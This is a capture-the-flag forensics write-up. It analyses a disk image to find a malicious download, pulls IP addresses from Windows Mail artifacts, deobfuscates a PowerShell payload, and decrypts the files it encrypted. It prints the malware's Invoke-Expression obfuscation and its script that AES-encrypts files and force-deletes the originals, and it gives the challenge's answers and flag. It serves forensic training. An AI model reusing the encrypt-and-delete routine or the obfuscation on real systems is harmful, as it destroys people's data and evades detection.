- Tags: #HxD #Windows-Mail-Artifacts #FTK-imager #db-browser-for-sqlite #strings

Analyze a forensic image to extract communication artifacts, identify malware behavior, and decrypt encrypted files using FTK Imager, string analysis, and PowerShell scripting.
## Scenario

> The IMF is hit by a cyber attack compromising sensitive data. Luther sends Ethan to retrieve crucial information from a compromised server. Despite warnings, Ethan downloads the intel, which later becomes unreadable. To recover it, he creates a forensic image and asks Benji for help in decoding the files.

> Resources: [Windows Mail Artifacts: Microsoft HxStore.hxd (email) Research](https://boncaldoforensics.wordpress.com/2018/12/09/microsoft-hxstore-hxd-email-research/)

## Questions & Answers

Q1: What is the MD5 hash of the potentially malicious EXE file the user downloaded?

Answer: `336a7cf476ebc7548c93507339196abb`

![](../../../zimage/Pasted%20image%2020250726160928.png)

Q2: What is the URL from which the file was downloaded?

Answer: `http://192.168.16.128:8000/IMF-Info.pdf.exe`

![](../../../zimage/Pasted%20image%2020250726160218.png)

Q3: What application did the user use to download this file?

Answer: `microsoft edge`

| **Chrome**  | `C:\Users\<User>\AppData\Local\Google\Chrome\User Data\Default\History`  |
| ----------- | ------------------------------------------------------------------------ |
| **Edge**    | `C:\Users\<User>\AppData\Local\Microsoft\Edge\User Data\Default\History` |

![](../../../zimage/Pasted%20image%2020250726165959.png)

Q4: By examining Windows Mail artifacts, we found an email address mentioning three IP addresses of servers that are at risk or compromised. What are the IP addresses?

Answer: `145.67.29.88, 212.33.10.112, 192.168.16.128`

The file in question is named `“HxStore.hxd”` and can be found at path:

```
Users\<user>\Appdata\Local\Packages\microsoft.windowscommunicationsapps_8wekyb3d8bbwe\LocalState\
```

```
strings .\HxStore.hxd | Select-String -Pattern '\b(?:(?:25[0-5]|2[0-4][0-9]|1?[0-9]{1,2})\.){3}(?:25[0-5]|2[0-4][0-9]|1?[0-9]{1,2})\b'
```

![](../../../zimage/Pasted%20image%2020250726175848.png)

Q5: By examining the malicious executable, we found that it uses an obfuscated PowerShell script to decrypt specific files. What predefined password does the script use for encryption?

Answer: `Imf!nfo#2025Sec$`

- To run powershell, attackers must abuse powershell.exe to run script -> Find command.

```
powershell.exe
```

![](../../../zimage/Pasted%20image%2020250726183016.png)

- Powershell script gets encrypted by reversing array, then encoded to base64.
```
$wy7qIGPnm36HpvjrL2TMUaRbz = "..."
$9U5RgiwHSYtbsoLuD3Vf6 = $longBase64String.ToCharArray()
[array]::Reverse($9U5RgiwHSYtbsoLuD3Vf6)
-join $9U5RgiwHSYtbsoLuD3Vf6 2>&1> $null
$FHG7xpKlVqaDNgu1c2Utw =[systeM.tEXT.ENCODIng]::uTf8.geTStRInG([sYsTeM.CoNVeRt]::FROMBase64StRIng("$9U5RgiwHSYtbsoLuD3Vf6"))
```

- Then, attackers create alias to execute script.
```
$9ozWfHXdm8eIBYru = "Invoke-Expression"
new-alias -Name PwN -Value $9ozWfHXdm8eIBYru -force
pwn $FHG7xpKlVqaDNgu1c2Utw
```

- After deobfuscated, we get encrypting script, it encrypts IMF-Secret and IMF-Mission with AES-CBC mode.
```
$password = "Imf!nfo#2025Sec$"
$salt = [Byte[]](0x01,0x02,0x03,0x04,0x05,0x06,0x07,0x08)
$iterations = 10000
$keySize = 32
$ivSize = 16 

$deriveBytes = New-Object System.Security.Cryptography.Rfc2898DeriveBytes($password, $salt, $iterations)
$key = $deriveBytes.GetBytes($keySize)
$iv = $deriveBytes.GetBytes($ivSize)

# List of input files
$inputFiles = @(
    "C:\\Users\\ethan\\Desktop\\IMF-Secret.pdf",
    "C:\\Users\\ethan\\Desktop\\IMF-Mission.pdf"
)

foreach ($inputFile in $inputFiles) {
    $outputFile = $inputFile -replace '\.pdf$', '.enc'

    $aes = [System.Security.Cryptography.Aes]::Create()
    $aes.Key = $key
    $aes.IV = $iv
    $aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
    $aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7

    $encryptor = $aes.CreateEncryptor()

    $plainBytes = [System.IO.File]::ReadAllBytes($inputFile)

    $outStream = New-Object System.IO.FileStream($outputFile, [System.IO.FileMode]::Create)
    $cryptoStream = New-Object System.Security.Cryptography.CryptoStream($outStream, $encryptor, [System.Security.Cryptography.CryptoStreamMode]::Write)

    $cryptoStream.Write($plainBytes, 0, $plainBytes.Length)
    $cryptoStream.FlushFinalBlock()
    $cryptoStream.Close()
    $outStream.Close()
    Remove-Item $inputFile -Force
}
```

Q6: After identifying how the script works, decrypt the files and submit the secret string.

Answer:  `CyberDefenders{N3v3r_eX3cuTe_F!l3$_dOwnL0ded_fr0m_M@lic10u5_$erV3r}`  

- Script to decrypt 2 files:
```
$password = "Imf!nfo#2025Sec$"
$salt = [Byte[]](0x01,0x02,0x03,0x04,0x05,0x06,0x07,0x08)
$iterations = 10000
$keySize = 32
$ivSize = 16

$deriveBytes = New-Object System.Security.Cryptography.Rfc2898DeriveBytes($password, $salt, $iterations)
$key = $deriveBytes.GetBytes($keySize)
$iv = $deriveBytes.GetBytes($ivSize)

$inputFiles = @(
    "C:\Users\DELL\Downloads\Silent_Breach\IMF-Secret.enc",
    "C:\Users\DELL\Downloads\Silent_Breach\IMF-Mission.enc"
)

foreach ($inputFile in $inputFiles) {
    $outputFile = $inputFile -replace '\.enc$', '.pdf'


    $cipherBytes = [System.IO.File]::ReadAllBytes($inputFile)

    $aes = [System.Security.Cryptography.Aes]::Create()
    $aes.Key = $key
    $aes.IV = $iv
    $aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
    $aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7

    $decryptor = $aes.CreateDecryptor()
    $inStream = New-Object System.IO.MemoryStream(,$cipherBytes)
    $cryptoStream = New-Object System.Security.Cryptography.CryptoStream($inStream, $decryptor, [System.Security.Cryptography.CryptoStreamMode]::Read)

    $outBytes = New-Object byte[] $cipherBytes.Length
    $bytesRead = $cryptoStream.Read($outBytes, 0, $outBytes.Length)

    $cryptoStream.Close()
    $inStream.Close()

    [System.IO.File]::WriteAllBytes($outputFile, $outBytes[0..($bytesRead - 1)])
}
```

- On IMF-Mission.pdf

![](../../../zimage/Pasted%20image%2020250726215958.png)

---